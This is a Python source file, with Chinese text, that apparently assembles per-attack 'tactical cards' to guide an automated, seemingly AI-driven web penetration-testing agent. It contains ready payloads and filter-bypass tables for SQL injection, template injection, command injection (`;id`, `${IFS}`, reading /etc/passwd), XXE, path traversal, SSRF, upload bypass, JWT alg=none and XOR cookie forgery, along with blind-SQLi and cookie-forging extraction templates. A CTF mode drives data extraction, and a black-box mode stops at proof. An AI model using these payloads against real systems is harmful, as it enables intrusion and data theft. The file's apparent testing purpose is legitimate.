#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""推式三段式战术状态卡引擎（零向量库/嵌入服务依赖）。
按 (attack, carrier_fingerprint, site_blackboard, working_memory, profile, allow_verify_script)
动态组装起手判据、受阻绕过表与完成门禁（<= 750 字符）。
"""
from __future__ import annotations

import os
import sys

_REPO_ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
_MVP_DIR = os.path.join(_REPO_ROOT, "mvp")
if _MVP_DIR not in sys.path:
    sys.path.insert(0, _MVP_DIR)

import parsers as _parsers  # noqa: E402

try:
    from . import contracts
except ImportError:
    import contracts  # type: ignore[no-redef]

MAX_CARD_CHARS = 750

_ATTACK_ALIASES = {
    "lfi": "path_traversal",
    "file_upload": "upload",
    "unrestricted_upload": "upload",
    "jwt_alg": "jwt_alg_none",
    "jwt": "jwt_alg_none",
}

# 12 类基础起手判据与受阻绕过基线（协议/语法层）
_BASE_CARDS: dict[str, tuple[str, str]] = {
    "sqli": (
        "先用单引号/数字算术区分字符型与数字型；若无报错回显，必须用两组独立代数布尔对"
        "（`' AND '1'='1` vs `' AND '1'='2` 及 `' AND '2'='2` vs `' AND '2'='3`，数字型去掉引号）"
        "交叉验证同路径响应骨架等价类翻转（真值未必比假值更长）；若仍一致再测 `UNION SELECT` 列数或时间差分。",
        "空格被拦改 `/**/`（Python `params=`/`data=` 字典会自动 URL 编码，字典值内写 `/**/` 或 `\\t`，勿写 `'%09'` 以免二次编码为 `%2509`）；"
        "关键字被拦改大小写混合；单引号被转义改试数字型无引号或双引号；注释符 `-- -` 无效改试 `#` 或闭合引号。",
    ),
    "ssti": (
        "优先调 `check_ssti` 做同语法双大素数乘积确认，或逐个单发多引擎算术探针"
        "（`{{7*7}}`、`${7*7}`、`<%= 7*7 %>`、`#{7*7}`）；确认算术求值（回显 49 且无原样公式）后再用"
        " `{{7*'7'}}` 区分 Jinja2（`7777777`）与 Twig（`49`）。",
        "`.` 或 `_` 受滤用下标与十六进制转义 `request['\\x5f\\x5fclass\\x5f\\x5f']` 或 `|attr()` 过滤器；"
        "`config` 不可用改走 `cycler.__init__.__globals__` / `lipsum.__globals__`。",
    ),
    "cmdi": (
        "保留参数合法前缀值，依次单独测试命令分隔符 `;id`、`|id`、`||id`、`&&id`、`%0aid`、`$(id)`；"
        "优先使用确定性算术/身份回显判据，勿将多项分隔符塞进同一请求。",
        "分号 `;` 被拦优先切换行 `%0a` 或管道 `|`；空格受滤改 `${IFS}`、`$IFS$9`、`%09` 或 `{cat,/etc/passwd}`；"
        "命令名受滤改单双引号穿插 `i''d` / `/bin/i?`。",
    ),
    "xxe": (
        "向 XML 解析入口优先发送无害内部实体展开探针 `<!DOCTYPE r [<!ENTITY w \"PARALLAX77\">]>` 验证 DTD 是否启用；"
        "确认解析后再验证 `SYSTEM \"file:///etc/passwd\"` 或带外回调。",
        "目标强校验标签结构时严禁盲发 `<root>`，必须调 `compute(op='xml_entity_fill')` 保留完整合法父子标签向各叶节点填槽；"
        "读取脚本源码遇 XML 特殊字符报错时改用 `php://filter/convert.base64-encode/resource=...`。",
    ),
    "auth_bypass": (
        "分三路系统排查：① 客户端状态篡改（检查响应头/Cookie 权限位与隐藏域，用 `check_cookies` 获取匿名状态值后调"
        " `compute(op='token_inspect')` 解码 JSON/键值对或识别定长密文）；② 动态语言松散比较与类型混淆"
        "（参数改为数组 `param[]=`，或测试 `0e` 哈希比较向量 `240610708` / `QNKCDZO`）；③ 空口令/缺失字段与头部覆盖。",
        "若状态 Cookie 为非分块对齐 Base64 二进制密文且页面/源码暴露默认状态结构（如 JSON/键值），"
        "立即调 `compute(op='xor_keystream', cipher_b64=..., known_plain=..., target_plain=...)` 反推 XOR 密钥流伪造令牌。",
    ),
    "xss": (
        "先观察输入落在 HTML 正文、标签属性还是 `<script>` 字符串上下文，只发针对当前上下文的最小闭合探针"
        "（HTML 正文 `<svg/onload=alert(1)>`；双引号属性 `\" autofocus onfocus=alert(1) x=\"`；JS 字符串 `';alert(1);//`）。",
        "`<script>` 标签被拦改用 `<img src=x onerror=alert(1)>` 或 `<details open ontoggle=alert(1)>`；"
        "括号/空格受滤改用 `<svg/onload=alert`1`>`；检查响应 `Content-Type` 必须为可执行 HTML/SVG 文档。",
    ),
    "path_traversal": (
        "保留参数基准前缀路径或直接替换文件名，依次验证 `../../../../etc/passwd` 与绝对路径 `/etc/passwd`；"
        "若目标是后端脚本（`.php`/`.py`），直接读源码常被服务端执行而不回显，需配合源码过滤器读取。",
        "`../` 被单次剥离改双写 `....//....//....//etc/passwd`；斜杠受滤改编码 `..%2f` 或双重编码 `..%252f`；"
        "PHP 环境读同源脚本用 `php://filter/convert.base64-encode/resource=index.php`。",
    ),
    "ssrf": (
        "向 URL/回调类参数提供受控地址，对比环回地址（`http://127.0.0.1/`、`http://localhost/`）与不可达端口响应差异；"
        "无回显场景结合带外回调确认服务端真实发起请求。",
        "`127.0.0.1` 字面受拦依次测 IPv6 `http://[::1]/`、十进制 `http://2130706433/`、短写 `http://127.1/`、"
        "十六进制 `http://0x7f000001/` 或 URL 解析歧义 `http://expected-host@127.0.0.1/`。",
    ),
    "upload": (
        "严格使用 `http_request` 的结构化 `files={字段名: {filename, content, content_type}}` 上传（勿手拼 multipart boundary）；"
        "先传合法后缀小文本摸清上传回显路径或访问 URL，再测可执行后缀并回读验证服务端是否真实解析执行。",
        "`.php` 被拦依次试 `.phtml`、`.php5`、`.phar`、大小写 `.PhP`、`.shtml` 或前端白名单 MIME（`image/png` + 文件头 `GIF89a`）；"
        "静态回显原代码不算 RCE，必须访问上传产物证明服务端执行（或渲染 SVG XSS）。",
    ),
    "idor": (
        "先读取当前身份自有对象建立字段与属主基线，再将路径/查询中的对象 ID（`id`/`uid`/`order_id`）替换为相邻值或跨租户 ID，"
        "严格核对响应是否返回非公开的他方敏感业务字段（空容器、脱敏占位或 401/403 错误页差异绝不判越权）。",
        "路径 ID 被拦时尝试查询/请求体同名参数覆盖（参数污染 `?id=own&id=target`）、更换 HTTP 读取方法或测试 UUID/零值/负值边界。",
    ),
    "unauth_access": (
        "在不携带认证凭据（匿名）条件下直接请求受保护资源，与已认证基线或公开页对比，确认真实返回受限业务数据而非登录框/通用 200 空壳页。",
        "若网关按头部或路径前缀鉴权，依次单独核验路径规范化（`/./`、`//`、`;/` 矩阵参数）、HTTP 方法切换（`GET`/`POST`/`HEAD`）"
        "与反向代理覆盖头（`X-Original-URL`、`X-Forwarded-For: 127.0.0.1`）。",
    ),
    "jwt_alg_none": (
        "先调 `check_jwt` 或 `compute(op='jwt_decode')` 解析当前令牌头与声明；调 `compute(op='jwt_sign', alg='none', payload=...)`"
        " 生成保留末尾句点的无签名令牌并在请求头回放验证服务端是否接受。",
        "`none` 小写被拒改试大小写变体 `None` / `NONE`；若同源发现泄露密钥，调 `compute(op='jwt_sign', alg='HS256', secret=...)`"
        " 签发提权声明并对比未篡改基线确认权限提升。",
    ),
    "cors": (
        "优先调用 `check_cors` 发送两组不同测试 `Origin`（如 `https://evil.example` 与 `https://evil2.example`），"
        "必须同时确认动态原样反射任意 Origin（非固定白名单）且 `Access-Control-Allow-Credentials: true`。",
        "任意源未反射时补充测试 `Origin: null`、目标域名后缀匹配 `https://<target>.evil.example` 及前缀拼接绕过。",
    ),
    "config_disclosure": (
        "直接匿名 GET 目标配置/监控/备份端点，核实响应 Content-Type 与正文中是否真实暴露运行时环境变量、组件精确版本、密钥或内部拓扑（排除 SPA 首页软 200 回退）。",
        "若根路径 403，测试常见子端点（如 `/actuator/env`、`/debug/vars`、`/.env`、`/.git/HEAD`、备份后缀 `.bak`/`.old`/`~`）。",
    ),
    "dir_listing": (
        "直接匿名 GET 目标目录路径（保留尾斜杠），核实响应是否真实返回 Web 服务器自动目录索引列表（如 `Index of /` 与子文件链接，排除 SPA 首页软 200 回退）。",
        "若当前目录受限，测试路径规范化变体（`//`、`/..%2f`）；确认目录索引开放后，优先只读检查列表中暴露的配置文件、备份文件（`.bak`/`.sql`/`.env`）或日志。",
    ),
}


_EXTRACTION_STAGE1: dict[str, str] = {
    "sqli": (
        "漏洞已证实但尚未读出目标数据，严禁重复基线布尔证明！若 `UNION SELECT` 可在页面回显文本，直接枚举当前库表名、列名并读取目标行；"
        "若仅布尔盲注（响应仅长度/状态二元翻转），立即调 `run_verify_script` 用 `bisect_ascii` 分段提取当前库表名、列名与目标字段。"
    ),
    "ssti": "模板算术求值已证实，禁止重复算术证明！沿已证实模板语法只读探查运行环境配置与可读目标文件。",
    "cmdi": "命令执行已证实，禁止重复 `id`/算术证明！沿已证实分隔符与空格绕过通道只读列出目录并读取目标文件。",
    "xxe": "XML 实体解析已证实！保持同源合法 XML 标签骨架，通过外部实体或源码编码过滤器读取目标文件。",
    "path_traversal": "任意文件读取已证实！结合已知路径线索或源码编码过滤器（如 `php://filter` base64）读取目标配置与关键文件。",
}


def canonical_skill_key(attack: str) -> str:
    raw = str(attack or "").strip().lower()
    return _ATTACK_ALIASES.get(raw, raw)


def _lookup_carrier_fp(task: dict, blackboard: dict | None) -> dict:
    if not isinstance(task, dict) or not isinstance(blackboard, dict):
        return {}
    cf_map = blackboard.get("carrier_fingerprints")
    if not isinstance(cf_map, dict) or not cf_map:
        return {}
    ep = str(task.get("endpoint") or "").strip()
    meth = str(task.get("method") or "GET").strip().upper()
    path = (contracts.url_path(ep).rstrip("/") or "/") if ep else "/"
    for cand in (f"{meth}|{path}", f"GET|{path}", f"POST|{path}"):
        val = cf_map.get(cand)
        if isinstance(val, dict):
            return val
    return {}


def _build_live_clue_prefix(
    skill_key: str,
    task: dict,
    cf: dict,
    bb: dict,
    wm: dict,
    *,
    focus_extraction: bool = False,
) -> str:
    notes: list[str] = []
    raw_cvec = wm.get("confirmed_vector") if isinstance(wm.get("confirmed_vector"), dict) else None
    if not raw_cvec and isinstance(task.get("_confirmed_vector"), dict):
        raw_cvec = task.get("_confirmed_vector")
    cvec = raw_cvec if isinstance(raw_cvec, dict) else {}
    cv_atk = canonical_skill_key(str(cvec.get("attack") or ""))
    if cvec and cvec.get("param") and (not cv_atk or cv_atk == skill_key):
        parts = [f"param={cvec['param']}"]
        if cvec.get("separator"):
            parts.append(f"sep={repr(cvec['separator'])}")
        if cvec.get("space_bypass") and cvec.get("space_bypass") != " ":
            parts.append(f"space={cvec['space_bypass']}")
        if cvec.get("close_prefix"):
            parts.append(f"close={repr(cvec['close_prefix'])}")
        notes.append("★已证实有效通道(" + ", ".join(parts) + ")，直接沿用该通道")

    bimodal = [str(x) for x in (cf.get("bimodal_params") or ()) if isinstance(x, str) and x] if isinstance(cf.get("bimodal_params"), list) else []
    reflects = [str(x) for x in (cf.get("reflects") or ()) if isinstance(x, str) and x] if isinstance(cf.get("reflects"), list) else []
    arith = [str(x) for x in (cf.get("arithmetic_eval_params") or ()) if isinstance(x, str) and x] if isinstance(cf.get("arithmetic_eval_params"), list) else []
    unescaped = cf.get("unescaped_chars") if isinstance(cf.get("unescaped_chars"), dict) else {}
    err_kinds = [str(x) for x in (cf.get("error_kinds") or ()) if isinstance(x, str) and x] if isinstance(cf.get("error_kinds"), list) else []

    if skill_key == "sqli":
        if focus_extraction:
            if bimodal:
                notes.append(f"D0 锁定二元载体参数 {','.join(bimodal[:3])}")
        elif "sql_error" in err_kinds:
            notes.append("D0 已触发 SQL 语法报错，优先用报错/UNION 算术提取确认")
        elif bimodal:
            notes.append(f"D0 确认参数 {','.join(bimodal[:3])} 存在稳定二元响应簇，第1步直接发两组独立代数布尔对验证等价类翻转")
    elif skill_key == "ssti":
        if focus_extraction:
            if arith or reflects:
                notes.append(f"D0 锁定回显/求值参数 {','.join((arith or reflects)[:3])}")
        elif arith:
            notes.append(f"D0 测绘发现参数 {','.join(arith[:3])} 存在算术求值迹象，立即调 check_ssti 锁定引擎")
        elif reflects:
            notes.append(f"参数 {','.join(reflects[:3])} 已确认页面回显，直接测试模板算术求值")
    elif skill_key == "xss" and unescaped:
        u_items = []
        for k, v in list(unescaped.items())[:3]:
            if isinstance(k, str) and k and isinstance(v, list):
                chars_s = "".join(str(ch) for ch in v if isinstance(ch, str) and ch)
                if chars_s:
                    u_items.append(f"{k}:{chars_s}")
        u_desc = "; ".join(u_items)
        if u_desc:
            notes.append(f"D0 测明未转义存活字符({u_desc})，直接围绕存活字符闭合上下文")
    elif skill_key == "xxe":
        skels = [s for s in (bb.get("xml_skeletons") or ()) if isinstance(s, dict) and isinstance(s.get("root"), str) and s.get("root")]
        if skels:
            s_roots = ", ".join(
                f"<{s['root']}>({','.join(str(lp) for lp in (s.get('leaf_paths') if isinstance(s.get('leaf_paths'), list) else ())[:3] if isinstance(lp, str) and lp)})"
                for s in skels[:2]
            )
            notes.append(f"同源黑板已捕获合法 XML 骨架 {s_roots}，必须保留该标签树向叶节点注入实体")
    elif skill_key == "auth_bypass":
        cks = [c for c in (bb.get("state_cookies") or ()) if isinstance(c, dict) and isinstance(c.get("name"), str) and c.get("name")]
        if cks:
            c_tags = ", ".join(f"{c['name']}[{str(c.get('encoding') or '?')},{int(c.get('decoded_len') or 0)}B]" for c in cks[:3])
            notes.append(f"目标下发状态 Cookie({c_tags})，优先调 check_cookies + compute(token_inspect/xor_keystream) 检验篡改")
        clues = [c for c in (bb.get("structural_clues") or ()) if isinstance(c, dict) and c.get("kind") in ("xor_crypto", "loose_compare")]
        if clues:
            notes.append("源码线索：" + ", ".join(f"{c['kind']}({str(c.get('detail') or '')[:24]})" for c in clues[:2]))

    return ("；".join(notes) + "。") if notes else ""


def _build_dynamic_filter_hint(wm: dict, blackboard: dict | None = None) -> str:
    wm_d = wm if isinstance(wm, dict) else {}
    bb_d = blackboard if isinstance(blackboard, dict) else {}
    fchars = [str(c) for c in (wm_d.get("filtered_chars") or ()) if isinstance(c, str) and c]
    bb_filters = [
        str(c.get("detail") or "").strip()
        for c in (bb_d.get("structural_clues") or ())
        if isinstance(c, dict)
        and str(c.get("kind") or "").strip() == "input_filter"
        and str(c.get("detail") or "").strip()
    ]
    if not fchars and not bb_filters:
        return ""
    low_set = {c.lower() for c in fchars}
    combined_low = " ".join([*(c.lower() for c in fchars), *(x.lower() for x in bb_filters)])
    tips: list[str] = []
    if fchars:
        joined = ",".join(fchars[:8])
        tips.append(f"已测拦截特征({joined})")
    if bb_filters:
        fb_joined = "; ".join(x[:48] for x in bb_filters[:2])
        tips.append(f"源码过滤规则({fb_joined})")
    if " " in fchars or (low_set & {"space", "whitespace", "%20"}) or r"\s" in combined_low:
        tips.append("禁空格→用 `${IFS}` / `/**/` / `%09`")
    if ";" in fchars or "semicolon" in low_set or ";" in combined_low:
        tips.append("禁分号→用 `%0a` 或 `|`")
    if "'" in fchars or "quote" in low_set or "'" in combined_low:
        tips.append("禁单引号→试无引号数字型或双引号")
    if any(k in combined_low for k in ("union", "select", "script", "../")):
        tips.append("命中黑名单关键字→换等价语法/双写/大小写或编码绕过")
    return "★" + "，".join(tips) + "。"


def _build_dod_stage(
    skill_key: str,
    task: dict,
    *,
    profile: str,
    allow_verify_script: bool,
) -> str:
    is_ctf = _parsers.is_ctf_profile(profile)
    if not is_ctf:
        return (
            "纯黑盒安全证实即停：取得双点独立可复现证据（如无害算术回显、两组独立布尔对翻转或跨身份敏感字段对照）"
            "后立即结束任务，严禁枚举业务库表、读取真实用户密文或发送破坏性请求。"
        )
    base_ctf = (
        "CTF 夺旗门禁：达成安全证实但响应未出现旗帜时严禁提前收尾，必须沿已证实通道继续执行受控只读提取。"
    )
    if not allow_verify_script:
        return base_ctf
    if skill_key == "sqli":
        meth = str(task.get("method") or "GET").strip().upper()
        if meth == "POST":
            return (
                base_ctf
                + "POST 盲注提取调 `run_verify_script` 用速率安全的 `bisect_ascii`（单次≤24字符）：\n"
                "  `s = bisect_ascii(lambda pos, mid: len(client.post(url, data={'字段': f\"前缀' AND ASCII(SUBSTR((SELECT ...),{pos},1))>{mid}#\"}).text)==真值长度, max_chars=24, start_pos=1); print(s)`"
            )
        return (
            base_ctf
            + "盲注提取调 `run_verify_script` 用速率安全的 `bisect_ascii`（单次≤24字符）：\n"
            "  `s = bisect_ascii(lambda pos, mid: '真特征' in client.get(url, params={'p': f\"基准' AND ASCII(SUBSTR((SELECT ...),{pos},1))>{mid}-- -\"}).text, max_chars=24, start_pos=1); print(s)`"
        )
    if skill_key == "auth_bypass":
        return (
            base_ctf
            + "状态 Cookie 伪造可调 `run_verify_script` 用 `xor_forge`：\n"
            "  `r0=client.get(url); f=xor_forge(client.get_cookie('键'), '已知明文', '目标明文'); print(client.get(url, cookies={'键': f}).text)`"
        )
    return base_ctf


def _trim_stage(text: str, budget: int) -> str:
    if len(text) <= budget:
        return text
    if budget <= 4:
        return text[:max(0, budget)]
    return text[: budget - 1].rstrip("，；、 ") + "…"


def render_tactical_card(
    task: dict,
    blackboard: dict | None = None,
    *,
    working_memory: dict | None = None,
    profile: str = "blackbox",
    allow_verify_script: bool = False,
    max_chars: int = MAX_CARD_CHARS,
) -> str:
    """渲染单任务三段式战术状态卡；完整保留第 3 段完成门禁与代码模板（绝不腰斩语法），未知类型返回空串。"""
    if not isinstance(task, dict):
        return ""
    skill_key = canonical_skill_key(str(task.get("attack") or ""))
    base_pair = _BASE_CARDS.get(skill_key)
    if base_pair is None:
        return ""
    base_start, base_bypass = base_pair
    bb = blackboard if isinstance(blackboard, dict) else {}
    wm = working_memory if isinstance(working_memory, dict) else {}
    cf = _lookup_carrier_fp(task, bb)

    is_ctf_extract = bool(_parsers.is_ctf_profile(profile) and task.get("focus_extraction") is True)
    if is_ctf_extract and skill_key in _EXTRACTION_STAGE1:
        if skill_key == "sqli" and not allow_verify_script:
            base_start = (
                "漏洞已证实但尚未读出目标数据，严禁重复基线布尔证明！"
                "直接沿已证实参数通道通过 `UNION SELECT` 回显或只读布尔对比提取当前库表名、列名与目标字段。"
            )
        else:
            base_start = _EXTRACTION_STAGE1[skill_key]
    live_prefix = _build_live_clue_prefix(
        skill_key, task, cf, bb, wm, focus_extraction=is_ctf_extract,
    )
    filt_prefix = _build_dynamic_filter_hint(wm, bb)
    dod_text = _build_dod_stage(skill_key, task, profile=profile, allow_verify_script=allow_verify_script)

    stage1 = f"1) 【现场画像与起手判据】{live_prefix}{base_start}"
    stage2 = f"2) 【受阻绕过表】{filt_prefix}{base_bypass}"
    stage3 = f"3) 【完成门禁 (DoD)】{dod_text}"
    card = "\n".join((stage1, stage2, stage3))

    cap = max(320, int(max_chars or MAX_CARD_CHARS))
    if len(card) <= cap:
        return card

    # 优先完整保护 stage3（含纯黑盒安全红线 DoD 与沙箱代码模板），将剩余预算按比例分配给 stage1 / stage2
    if len(stage3) + 64 <= cap:
        rem = cap - len(stage3) - 2
        s1_cap = max(32, int(rem * 0.58))
        s2_cap = max(32, rem - s1_cap)
        if len(stage1) <= s1_cap:
            s2_cap = rem - len(stage1)
        elif len(stage2) <= s2_cap:
            s1_cap = rem - len(stage2)
        return "\n".join((_trim_stage(stage1, s1_cap), _trim_stage(stage2, s2_cap), stage3))
    return card[: cap - 1].rstrip() + "…"
